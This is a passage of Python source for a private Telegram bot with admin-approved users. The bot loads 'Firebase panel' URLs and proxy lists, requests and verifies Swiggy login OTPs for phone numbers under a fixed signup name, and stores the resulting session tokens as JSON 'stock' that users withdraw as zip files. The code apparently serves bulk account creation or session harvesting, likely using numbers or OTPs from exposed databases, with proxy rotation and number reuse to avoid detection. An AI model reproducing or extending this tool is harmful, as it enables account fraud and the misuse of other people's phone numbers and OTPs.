            f"Mode: *Private DM Only (100% Isolated Data)*",
            parse_mode="Markdown", reply_markup=admin_keyboard())
        return
    if text == "➕ Add Firebase":
        await update.message.reply_text("➕ Send Realtime DB URL(s) or a file containing URLs (space or newline separated).\nSupported formats: `myproject`, `https://x.firebaseio.com`, regional URLs, or sref links.", parse_mode="Markdown")
        context.user_data["awaiting_fb_add"] = True; return
    if text == "📋 List Firebase":
        urls = load_firebase_urls(uid)
        if not urls: await update.message.reply_text("📋 No Firebase URLs configured."); return
        lines = [f"📋 *{len(urls)} Configured Firebase(s):*", ""] + [f"{i}. `{u}`" for i, u in enumerate(urls, 1)]
        await _send_long_msg(update.message, "\n".join(lines)); return
    if text == "➖ Remove Firebase":
        urls = load_firebase_urls(uid)
        if not urls: await update.message.reply_text("❌ No Firebase URLs to remove."); return
        rows = [[InlineKeyboardButton(f"❌ {_short(u)}", callback_data=f"fb_del:{i}")] for i, u in enumerate(urls[:30])]
        rows.append([InlineKeyboardButton(f"🗑 Remove ALL ({len(urls)})", callback_data="fb_del_all")])
        await update.message.reply_text("Select a Firebase URL to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if text == "🌐 Proxies":
        plist = u_proxy_list(uid)
        lines = [f"🌐 *Configured Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
            if len(plist) > 20: lines.append(f"… +{len(plist) - 20} more")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await update.message.reply_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return
    if text == "🛑 Stop Batch":
        btask = user_batch_tasks.get(uid)
        if not user_batch_running.get(uid) and (btask is None or btask.done()):
            await update.message.reply_text("ℹ️ No batch is currently running.", reply_markup=main_keyboard(uid)); return
        user_batch_stop[uid] = True
        if btask is not None and not btask.done(): btask.cancel()
        await update.message.reply_text("🛑 Batch stopped.", reply_markup=main_keyboard(uid)); return
    if text == "🚀 Run Batch":
        if user_batch_running.get(uid):
            await update.message.reply_text("⏳ A batch is already running. Tap *🛑 Stop Batch* to stop.",
                                            parse_mode="Markdown", reply_markup=running_keyboard()); return
        urls = load_firebase_urls(uid)
        if not urls:
            await update.message.reply_text("❌ Please add a Firebase URL first."); return
        context.user_data["awaiting_batch_start"] = True
        await update.message.reply_text(
            f"🔢 *Start Panel Selection*\n━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Total configured Firebase panels: *{len(urls)}*\n"
            f"Enter the panel number to start from (1 to {len(urls)}):\n"
            f"Send `/cancel` to abort.",
            parse_mode="Markdown"); return
    if text == "✍️ Manual":
        context.user_data.clear(); context.user_data["manual"] = {"step": "phone"}
        await update.message.reply_text(
            "📱 **Step 1 of 2: Enter Mobile Number**\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "Please enter the **10-digit mobile number** (e.g., `9876543210`):",
            parse_mode="Markdown"); return
    if text == "📊 Status":
        urls = load_firebase_urls(uid)
        usess = user_active_sessions.get(uid) or {}
        plist = u_proxy_list(uid)
        stale_cnt = len(u_load_stale(uid))
        lines = ["📊 *System Status*", f"Running : *{'Yes' if user_batch_running.get(uid) else 'No'}*",
                 f"FBs     : *{len(urls)}*", f"Sessions: *{len(usess)}*",
                 f"Proxies : *{len(plist)}*", f"Stale   : *{stale_cnt}*"]
        if usess:
            lines.append(""); lines.append("✅ *Active Sessions:*")
            for p in sorted(usess.keys())[:20]: lines.append(f"• `{p}`")
        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(uid)); return
    if text == "📤 Withdraw":
        stock = len(u_ready_json_files(uid)); context.user_data["await_withdraw"] = True
        await update.message.reply_text(f"📦 Available JSON Stock: *{stock}*\nEnter the quantity you want to withdraw, or send `/cancel`.",
                                        parse_mode="Markdown", reply_markup=main_keyboard(uid)); return
    if text == "🚪 Reset":
        btask = user_batch_tasks.get(uid)
        if btask is not None and not btask.done():
            user_batch_stop[uid] = True; btask.cancel()
        user_batch_running[uid] = False; context.user_data.clear(); wiped = u_wipe_store(uid)
        await update.message.reply_text(
            "✅ *Reset Complete*\n"
            f"Used Numbers  : `{wiped['numbers']}`\n"
            f"Ready JSON    : `{wiped['ready']}`\n"
            f"Withdrawn JSON: `{wiped['withdrawn']}`\n"
            "All records cleared. Numbers can now be reused.",
            parse_mode="Markdown", reply_markup=main_keyboard(uid)); return

async def document_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    if context.user_data.get("awaiting_fb_add"):
        doc = update.message.document
        if not doc:
            return
        context.user_data["awaiting_fb_add"] = False
        orig_name = doc.file_name or "file.txt"
        status_msg = await update.message.reply_text(f"⏳ Extracting Firebase links from `{orig_name}`...", parse_mode="Markdown")
        try:
            tg_file = await context.bot.get_file(doc.file_id)
            raw_bytes = await tg_file.download_as_bytearray()
            try:
                decoded_text = raw_bytes.decode("utf-8")
            except UnicodeDecodeError:
                decoded_text = raw_bytes.decode("latin-1", errors="replace")

            added, errors = [], []
            for c in _extract_firebase_candidates_from_text(decoded_text):
                try:
                    norm = _normalize_fb_url(c)
                    add_firebase_url(uid, norm)
                    if norm not in added:
                        added.append(norm)
                except Exception as e:
                    errors.append(f"{c}: {e}")

            total_urls = load_firebase_urls(uid)
            out_lines = [f"📄 *File:* `{orig_name}`"]
            if added:
                out_lines.append(f"✅ *Added ({len(added)}):*")
                out_lines += [f"• `{_short(u)}`" for u in added[:30]]
                if len(added) > 30:
                    out_lines.append(f"… +{len(added) - 30} more")
            if errors:
                out_lines.append(f"\n❌ *Skipped ({len(errors)}):*")
                out_lines += [f"• {e}" for e in errors[:15]]
            out_lines.append(f"\n🔥 Total saved: *{len(total_urls)}*")
            await status_msg.delete()
            await _send_long_msg(update.message, "\n".join(out_lines), reply_markup=main_keyboard(uid))
        except Exception as e:
            log.warning(f"fb file extract error: {e}")
            await status_msg.edit_text(f"❌ Failed to read file: `{e}`", parse_mode="Markdown")
        return

    if not context.user_data.get("awaiting_txt_convert"):
        await update.message.reply_text(
            "ℹ️ Tap *📄 Convert to TXT* first before sending a file for conversion.",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    doc = update.message.document
    if not doc:
        return

    orig_name = doc.file_name or f"file_{int(time.time())}"
    base_name, _ = os.path.splitext(orig_name)
    txt_filename = f"{base_name}.txt"

    status_msg = await update.message.reply_text(f"⏳ Converting `{orig_name}` to `.txt`...", parse_mode="Markdown")
    try:
        tg_file = await context.bot.get_file(doc.file_id)
        raw_bytes = await tg_file.download_as_bytearray()
        try:
            decoded_text = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            decoded_text = raw_bytes.decode("latin-1", errors="replace")

        out_bio = io.BytesIO(decoded_text.encode("utf-8"))
        out_bio.name = txt_filename
        await update.message.reply_document(
            document=out_bio,
            filename=txt_filename,
            caption=f"✅ Converted: `{orig_name}` ➔ `{txt_filename}`",
            parse_mode="Markdown",
            reply_markup=main_keyboard(uid)
        )
        await status_msg.delete()
    except Exception as e:
        log.warning(f"txt convert error: {e}")
        await status_msg.edit_text(f"❌ Conversion failed: `{e}`", parse_mode="Markdown")

async def free_text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    txt = (update.message.text or "").strip()
    if context.user_data.get("awaiting_batch_start"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_batch_start", None)
            await update.message.reply_text("❌ Batch start cancelled.", reply_markup=main_keyboard(uid))
            return
        urls = load_firebase_urls(uid)
        if not urls:
            context.user_data.pop("awaiting_batch_start", None)
            await update.message.reply_text("❌ Please add a Firebase URL first.", reply_markup=main_keyboard(uid))
            return
        digits = re.sub(r"\D", "", txt)
        if not digits:
            await update.message.reply_text(f"❌ Please enter a valid panel number between 1 and {len(urls)}, or `/cancel`.", parse_mode="Markdown")
            return
        start_num = int(digits)
        if start_num < 1 or start_num > len(urls):
            await update.message.reply_text(f"❌ Number must be between 1 and {len(urls)}. Try again or `/cancel`.", parse_mode="Markdown")
            return
        context.user_data.pop("awaiting_batch_start", None)
        if user_batch_running.get(uid):
            await update.message.reply_text("⏳ A batch is already running. Tap *🛑 Stop Batch* to stop.",
                                            parse_mode="Markdown", reply_markup=running_keyboard())
            return
        user_batch_running[uid] = True
        user_batch_stop[uid] = False
        user_batch_tasks[uid] = asyncio.create_task(run_batch(context.application, uid, chat_id, start_panel=start_num))
        await update.message.reply_text(
            f"🚀 Firebase batch started from panel *{start_num}/{len(urls)}*…\nTap *🛑 Stop Batch* anytime to stop and view the report.",
            parse_mode="Markdown", reply_markup=running_keyboard())
        return

    if context.user_data.get("awaiting_add_admin"):
        if not is_admin(uid):
            context.user_data.pop("awaiting_add_admin", None)
            await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
            return
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_add_admin", None)
            await update.message.reply_text("❌ Operation cancelled.", reply_markup=main_keyboard(uid))
            return
        clean_id = re.sub(r"\D", "", txt)
        if not clean_id or len(clean_id) < 5:
            await update.message.reply_text(
                "❌ Please enter a valid numeric **Telegram User ID** (e.g., `123456789`) or send `/cancel`:",
                parse_mode="Markdown")
            return
        target_uid = int(clean_id)
        context.user_data.pop("awaiting_add_admin", None)
        if is_admin(target_uid):
            await update.message.reply_text(
                f"ℹ️ `{target_uid}` is already an Owner Admin.",
                parse_mode="Markdown", reply_markup=main_keyboard(uid))
            return
        grant_bot_access(target_uid)
        await update.message.reply_text(
            f"✅ *Access Granted!*\n━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 User ID: `{target_uid}`\n"
            f"This user can now access the bot with 100% isolated storage.",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_txt_convert"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_txt_convert", None)
            await update.message.reply_text("✅ Convert to TXT mode closed.", reply_markup=main_keyboard(uid))
            return
        await update.message.reply_text(
            "📎 Please upload a **file (Document)** to convert it into `.txt`.\n(Send `/cancel` to exit)",
            parse_mode="Markdown")
        return

    if context.user_data.get("awaiting_proxy_add"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_proxy_add", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        added, errors = [], []
        for line in txt.splitlines():
            line = line.strip()
            if not line: continue
            ok, msg = u_proxy_add(uid, line)
            (added if ok else errors).append(msg if ok else f"{line[:40]}: {msg}")
        context.user_data.pop("awaiting_proxy_add", None); plist = u_proxy_list(uid)
        body = []
        if added:
            body.append(f"✅ *Added {len(added)}:*"); body += [f"• `{mask_proxy(a)}`" for a in added]
        if errors:
            body.append(f"\n❌ *Skipped {len(errors)}:*"); body += [f"• {e}" for e in errors]
        body.append(f"\n🌐 Total proxies: *{len(plist)}*")
        await _send_long_msg(update.message, "\n".join(body), reply_markup=main_keyboard(uid)); return
    if context.user_data.get("await_withdraw"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("await_withdraw", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        digits = re.sub(r"\D", "", txt); stock = len(u_ready_json_files(uid))
        if not digits: await update.message.reply_text(f"Please enter a valid number. Available stock: {stock}."); return
        qty = int(digits)
        if qty < 1 or qty > stock: await update.message.reply_text(f"Available stock is {stock}. Enter a number between 1 and {stock}."); return
        context.user_data.pop("await_withdraw", None); files = u_take_json_files(uid, qty)
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
            for path in files: zf.write(path, arcname=os.path.basename(path))
        bio.seek(0)
        bio.name = f"{uid}_{qty}.zip"
        await update.message.reply_document(document=bio, filename=bio.name,
                                            caption=f"Withdrew {qty} file(s). Remaining stock: {len(u_ready_json_files(uid))}."); return
    if context.user_data.get("awaiting_fb_add"):
        context.user_data["awaiting_fb_add"] = False
        added, errors = [], []
        for c in _extract_firebase_candidates_from_text(txt):
            try:
                norm = _normalize_fb_url(c)
                add_firebase_url(uid, norm)
                if norm not in added:
                    added.append(norm)
            except Exception as e:
                errors.append(f"{c}: {e}")
        msg = []
        if added:
            msg.append("✅ *Added:*"); msg += [f"• `{_short(u)}`" for u in added]
        if errors:
            msg.append("\n❌ *Skipped:*"); msg += [f"• {e}" for e in errors]
        total_urls = load_firebase_urls(uid)
        msg.append(f"\n🔥 Total saved: *{len(total_urls)}*")
        await _send_long_msg(update.message, "\n".join(msg), reply_markup=main_keyboard(uid)); return
    manual = context.user_data.get("manual")
    if manual:
        step = manual.get("step")
        if step == "phone":
            phone = _clean_phone(txt)
            if not phone:
                await update.message.reply_text("❌ **Invalid Number!** Please enter a valid 10-digit mobile number:", parse_mode="Markdown"); return
            _proxy_pool_ctx.set(u_proxy_list(uid))
            _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
            status_msg = await update.message.reply_text(f"⏳ Requesting OTP for `{phone}`...", parse_mode="Markdown")
            res = await request_otp(phone)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **OTP Send Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            manual["phone"] = phone; manual["pending"] = res; manual["step"] = "login_otp"
            context.user_data["manual"] = manual
            await status_msg.edit_text(f"✅ **OTP Sent Successfully!** 🚀\n📱 Number: `{phone}`\n\n💬 Please enter the **OTP code** below:", parse_mode="Markdown"); return
        if step == "login_otp":
            otp = re.sub(r"\D", "", txt)
            if not (4 <= len(otp) <= 8):
                await update.message.reply_text("❌ Please enter a valid OTP."); return
            pending = manual.get("pending") or {}; phone = manual.get("phone") or ""
            _proxy_pool_ctx.set(u_proxy_list(uid))
            _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
            status_msg = await update.message.reply_text("⏳ Verifying OTP with Swiggy server...")
            res = await verify_otp(pending, otp, name=SIGNUP_NAME)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **Verification Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            session = res["session"]; _ensure_token(session); txt_json = session_json_text(session)
            await _push_json(context.bot, uid, chat_id, phone, txt_json)
            await status_msg.edit_text(
                f"🎉 **Login Successful!** ✨\n━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📱 Mobile: `{phone}`\n🆔 Customer ID: `{session.get('customerId')}`\n\n"
                f"```json\n{txt_json}\n```", parse_mode="Markdown")
            context.user_data.pop("manual", None); return
    await update.message.reply_text("🤷 Please use the keyboard buttons below.", reply_markup=main_keyboard(uid))

# ─── CALLBACKS ───
async def fb_del_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    uid = q.from_user.id if q.from_user else 0
    if not is_approved(uid):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""; urls = load_firebase_urls(uid)
    if data == "fb_del_all": clear_firebase_urls(uid); await q.edit_message_text("🗑 All Firebase URLs removed."); return
    if data.startswith("fb_del:"):
        try: idx = int(data.split(":", 1)[1])
        except ValueError: await q.edit_message_text("❌ Invalid selection."); return
        if 0 <= idx < len(urls):
            removed = urls.pop(idx); save_firebase_urls(uid, urls)
            await q.edit_message_text(f"🗑 Removed `{_short(removed)}`\nRemaining: *{len(urls)}*", parse_mode="Markdown")

async def proxy_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    uid = q.from_user.id if q.from_user else 0
    if not is_approved(uid):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "px:add":
        context.user_data["awaiting_proxy_add"] = True
        await q.edit_message_text(
            "📥 Send one or more proxies, one per line:\n"
            "• `http://user:pass@host:port`\n• `socks5://host:port`\n• `host:port`\n• `host:port:user:pass`\n\n"
            "Send `/cancel` to abort.", parse_mode="Markdown"); return
    if data == "px:clear": u_proxy_clear(uid); await q.edit_message_text("🧹 All proxies cleared."); return
    if data == "px:rm":
        plist = u_proxy_list(uid)
        if not plist: await q.edit_message_text("No proxies configured to remove."); return
        rows = []
        for i, p in enumerate(plist[:20]):
            rows.append([InlineKeyboardButton(f"❌ {mask_proxy(p)}", callback_data=f"px:del:{i}")])
        rows.append([InlineKeyboardButton("◀️ Back", callback_data="px:back")])
        await q.edit_message_text("Select a proxy to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if data.startswith("px:del:"):
        idx = int(data.split(":")[2]); ok, msg = u_proxy_remove(uid, idx); plist = u_proxy_list(uid)
        body = (f"🗑 Removed: `{mask_proxy(msg)}`\n" if ok else f"❌ {msg}\n") + f"Remaining: *{len(plist)}*"
        await q.edit_message_text(body, parse_mode="Markdown"); return
    if data == "px:back":
        plist = u_proxy_list(uid); lines = [f"🌐 *Configured Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await q.edit_message_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return

async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    uid = q.from_user.id if q.from_user else 0
    if not is_admin(uid):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "adm:close": await q.edit_message_text("Closed."); return
    if data == "adm:users":
        extra_users = [(u, rec) for u, rec in sorted(bot_users.items()) if u not in ADMIN_IDS and is_approved(u)]
        if not extra_users:
            await q.edit_message_text(
                "👥 *Authorized Users:* 0\n\nNo additional users have been authorized yet. Tap *➕ Add Admin* to grant access.",
                parse_mode="Markdown", reply_markup=admin_keyboard())
            return
        rows = []
        for u, rec in extra_users[:20]:
            label = f"❌ {rec.get('name', 'User')} ({u})"
            rows.append([InlineKeyboardButton(label, callback_data=f"adm:del_u:{u}")])
        rows.append([InlineKeyboardButton("◀️ Back", callback_data="adm:panel")])
        await q.edit_message_text(
            f"👥 *Authorized Users ({len(extra_users)}):*\nSelect a user to revoke access:",
            parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(rows))
        return
    if data.startswith("adm:del_u:"):
        try:
            target_uid = int(data.split(":")[2])
        except ValueError:
            return
        revoke_bot_access(target_uid)
        await q.edit_message_text(
            f"🗑 Access revoked for User `{target_uid}`.",
            parse_mode="Markdown", reply_markup=admin_keyboard())
        return
    if data == "adm:clear_fb":
        await q.edit_message_text("⚠️ *Clear ALL of your configured Firebase URLs?*", parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("✅ Yes, clear", callback_data="adm:clear_fb_yes"),
                InlineKeyboardButton("❌ Cancel", callback_data="adm:panel")]])); return
    if data == "adm:clear_fb_yes":
        clear_firebase_urls(uid)
        await q.edit_message_text("🔥 *Your Firebase URLs have been cleared.*", parse_mode="Markdown", reply_markup=admin_keyboard()); return
    if data == "adm:panel":
        extra_users = [u for u in bot_users if u not in ADMIN_IDS and is_approved(u)]
        await q.edit_message_text(
            f"🛠 *Admin Panel*\n"
            f"Owner ID: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\n"
            f"Authorized Users: *{len(extra_users)}*\n"
            f"Mode: *Private DM Only (100% Isolated Data)*",
            parse_mode="Markdown", reply_markup=admin_keyboard()); return

# ─── MAIN ───
def main():
    load_bot_users()

    def _exc_handler(loop, context):
        msg = context.get("message", "")
        if any(x in msg for x in ("GeneratorExit", "Task was destroyed", "never retrieved")): return
        loop.default_exception_handler(context)
    try:
        loop = asyncio.get_event_loop(); loop.set_exception_handler(_exc_handler)
    except Exception: pass

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd, filters=filters.ChatType.PRIVATE))
    app.add_handler(MessageHandler(
        filters.ChatType.PRIVATE & filters.Regex(
            r"^(🚀 Run Batch|✍️ Manual|📄 Convert to TXT|📊 Status|"
            r"➕ Add Firebase|📋 List Firebase|➖ Remove Firebase|"
            r"🌐 Proxies|📤 Withdraw|🚪 Reset|➕ Add Admin|🛠 Admin Panel|🛑 Stop Batch)$"),
        button_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.Document.ALL, document_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.TEXT & ~filters.COMMAND, free_text_handler))
    app.add_handler(CallbackQueryHandler(fb_del_callback, pattern=r"^fb_del"))
    app.add_handler(CallbackQueryHandler(proxy_callback, pattern=r"^px:"))
    app.add_handler(CallbackQueryHandler(admin_callback, pattern=r"^adm:"))
    log.info(f"🌐 v5 private DM ready (isolated per user) · admins={sorted(ADMIN_IDS)} · name={SIGNUP_NAME} · sms_wait={int(SMS_WAIT_TIMEOUT)}s")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
